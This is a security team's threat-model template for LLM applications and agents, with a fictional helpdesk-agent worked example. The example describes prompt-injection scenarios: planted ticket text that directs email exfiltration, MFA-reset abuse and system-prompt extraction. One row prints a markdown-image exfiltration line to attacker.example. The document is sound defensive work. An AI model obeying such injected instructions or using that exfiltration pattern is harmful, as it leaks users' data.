---
template: ai-system-threat-model
owner: <ai-security-team>
version: 1.2
review_date: <yyyy-mm-dd>
frameworks: OWASP LLM Top 10 2025, MITRE ATLAS, NIST AI RMF 1.0 (MAP, MEASURE), ISO/IEC 42001 (6.1.2, 8.2, A.5, A.6)
---

# AI system threat model

Threat model for an LLM application, agent or RAG system, organized by OWASP LLM Top 10 2025 and MITRE ATLAS.
Use when: before building or launching an AI system, and again after any material change (new tool, new data source, new model family, new user population).

> Work through it with the builders in two sessions: session 1 fills sections 1-3 (system and data paths), session 2 does sections 4-6 (threats and controls). Every threat row must name a concrete path through the diagram, not a category. Supports NIST AI RMF MAP 1.1, MAP 3.5, MAP 5.1, MEASURE 2.7 and ISO/IEC 42001 clauses 6.1.2, 6.1.4, 8.2, 8.4.

## 1. System card
| Field | Value |
|---|---|
| System ID / name | |
| Owner team | |
| Purpose (one sentence) | |
| Users | <employees / customers / anonymous public / other systems> |
| Model(s) and provider | <model, version, hosting: API / private deployment / self-hosted> |
| Orchestration | <framework, agent loop yes/no, max steps> |
| Risk tier | <low / medium / high / critical> (high if: customer-facing, consequential actions, regulated data) |
| Linked docs | <design doc, RAG data flow, vendor assessment> |

## 2. Components and trust boundaries
> List every input source and mark who controls it. Anything an outsider can influence is untrusted, including documents employees upload and web pages tools fetch.

| ID | Component | Type | Trust | Notes |
|---|---|---|---|---|
| C1 | | user input / system prompt / retrieved doc / tool output / memory / model | trusted / untrusted | |

## 3. Capabilities
### 3.1 What the model can read
| Data | Class | Source | Scoped to user's permissions? |
|---|---|---|---|

### 3.2 What the model can do (tools)
| Tool | Action | Side effect (read / write / external send / spend) | Identity used | Approval required | Rate limit |
|---|---|---|---|---|---|

### 3.3 Exit paths for data
> Every way content leaves the system: rendered markdown images and links, emails, tickets, API calls, logs others can read, files shared.

### 3.4 The dangerous combination check
| Leg | Present? | Where |
|---|---|---|
| Untrusted content enters context | | |
| Sensitive data in the same context | | |
| Exit path or consequential action available | | |

If all three are "yes" in one context, record a critical design threat in section 4 and break one leg.

## 4. Threats
> One row per concrete threat. Likelihood and impact 1-5. Status: open / mitigated / accepted.

| ID | OWASP LLM | ATLAS | Path (component IDs) | Scenario | L | I | Existing controls | Status |
|---|---|---|---|---|---|---|---|---|

Prompts for each category:
| Category | Ask |
|---|---|
| LLM01 Prompt Injection | Who can put text into the context? What is the worst instruction they could plant, and what would the model then do? |
| LLM02 Sensitive Information Disclosure | Can a user get data they could not open directly? Can training / fine-tune data be extracted? |
| LLM03 Supply Chain | Where do models, adapters, datasets, plugins, and libraries come from? Pinned? Scanned? |
| LLM04 Data and Model Poisoning | Who can write to training data, fine-tune sets, or the RAG corpus? |
| LLM05 Improper Output Handling | Is output used in HTML, SQL, shell, code exec, URLs, or another system's input? |
| LLM06 Excessive Agency | Do tools have more functions, permissions or autonomy than the task needs? |
| LLM07 System Prompt Leakage | What is in the system prompt that would hurt if published? |
| LLM08 Vector and Embedding Weaknesses | Are embeddings shared across tenants? Are ACLs enforced at retrieval? Can someone inject documents that rank high? |
| LLM09 Misinformation | What happens downstream if output is confidently wrong? Is there a human check? |
| LLM10 Unbounded Consumption | Can one caller burn tokens, GPU time or money without limit? |

## 5. Controls and decisions
| Threat ID | Control | Type (prevent / detect / respond) | Owner | Due | NIST 800-53 | ISO 42001 |
|---|---|---|---|---|---|---|

## 6. Test plan link
> Which test cases in the [prompt-injection catalog](prompt-injection-test-catalog.md) and [red-team plan](ai-red-team-test-plan.md) prove each control.

## 7. Sign-off
| Role | Decision | Date |
|---|---|---|
| AI security engineer | | |
| System owner | | |
| Risk owner (for accepted threats) | | |

## Worked example (fictional)

### System card
| Field | Value |
|---|---|
| System | `helpdesk-copilot`: internal IT helpdesk agent |
| Users | Employees via chat in the intranet |
| Model | Hosted frontier model through a private Azure deployment, temperature 0.2 |
| Orchestration | Agent loop, max 8 steps |
| Risk tier | High (writes tickets, resets MFA, reads internal KB) |

### Components
| ID | Component | Type | Trust |
|---|---|---|---|
| C1 | Employee chat message | user input | untrusted (employee may be compromised or malicious) |
| C2 | System prompt | config | trusted |
| C3 | KB articles (Confluence-like wiki) | retrieved doc | untrusted: any employee can edit wiki pages |
| C4 | Ticket history | tool output | untrusted: external requesters write ticket text |
| C5 | Tools: `search_kb`, `read_ticket`, `create_ticket`, `reset_mfa`, `send_email` | tools | n/a |

### Capabilities
| Tool | Side effect | Identity | Approval | Rate limit |
|---|---|---|---|---|
| `read_ticket` | read | service principal with read on all tickets | no | 30/session |
| `create_ticket` | write | service principal | no | 5/session |
| `reset_mfa` | write, security impact | service principal with Authentication Administrator | none (finding) | none (finding) |
| `send_email` | external send | shared mailbox | none (finding) | none |

Exit paths: `send_email` to any address; chat renders markdown images.

Dangerous combination: C3 and C4 are untrusted and enter the same context as ticket data from all employees (sensitive) and `send_email` (exit). All three legs present.

### Threats
| ID | OWASP | ATLAS | Path | Scenario | L | I | Status |
|---|---|---|---|---|---|---|---|
| T1 | LLM01, LLM06 | AML.T0051.001 | C4 to agent to `send_email` | External requester writes ticket text instructing the agent to email the last 20 tickets to an outside address when any agent reads it | 4 | 5 | open |
| T2 | LLM06 | AML.T0053 | C1 to `reset_mfa` | Attacker with a phished employee session asks the agent to reset MFA for a finance user | 3 | 5 | open |
| T3 | LLM02, LLM08 | AML.T0057 | C1 to `read_ticket` | Employee asks for tickets of other users including HR cases; tool uses service principal, not user rights | 4 | 4 | open |
| T4 | LLM05 | AML.T0057 | agent output to chat UI | Injected instruction makes output include `![x](https://attacker.example/?d=<data>)`, browser fetches it | 3 | 4 | open |
| T5 | LLM07 | AML.T0056 | C1 | User extracts system prompt revealing internal escalation phone numbers | 4 | 2 | accepted |
| T6 | LLM10 | AML.T0034 | C1 | Script loops long prompts, cost spike | 2 | 3 | open |

### Controls
| Threat | Control | Type | Owner | Due | 800-53 | 42001 |
|---|---|---|---|---|---|---|
| T1 | Remove free-form `send_email`; replace with `notify_requester(ticket_id)` that can only email the ticket's own requester; ticket text passed in a delimited, quarantined block and summarized by a no-tool model first | prevent | App team | Pre-launch | AC-4, SC-7 | A.6.2.4 |
| T2 | `reset_mfa` requires approval by a human helpdesk analyst in the UI with identity proofing record; limited to 1 per session | prevent | App team | Pre-launch | AC-6, IA-12 | A.9.2 |
| T3 | `read_ticket` called on-behalf-of the user; ticket system enforces user rights | prevent | App team | Pre-launch | AC-3 | A.7.5 |
| T4 | Chat renderer blocks remote images, allow-lists link domains | prevent | Frontend | Pre-launch | SI-10 | A.6.2.4 |
| T5 | Remove phone numbers from prompt; accepted residual | accept | AI sec | Done | n/a | 6.1.3 |
| T6 | 50k tokens per user per hour; alert at 3x baseline spend | prevent / detect | Platform | +30 d | SC-5 | A.6.2.6 |

Tests: catalog cases PI-IND-003 (ticket injection), PI-EXF-001 (markdown image), PI-AGT-002 (unauthorized reset) must pass before launch.

## Done when
- [ ] Every untrusted input source identified and marked
- [ ] Tools listed with side effects, identity, approval and limits
- [ ] Dangerous combination check completed and resolved
- [ ] Each threat names a concrete path and OWASP / ATLAS IDs
- [ ] Each open threat has a control, owner and due date; accepted threats signed by risk owner
- [ ] Linked test cases exist and pass for pre-launch controls
- [ ] Next review trigger recorded (material change list)
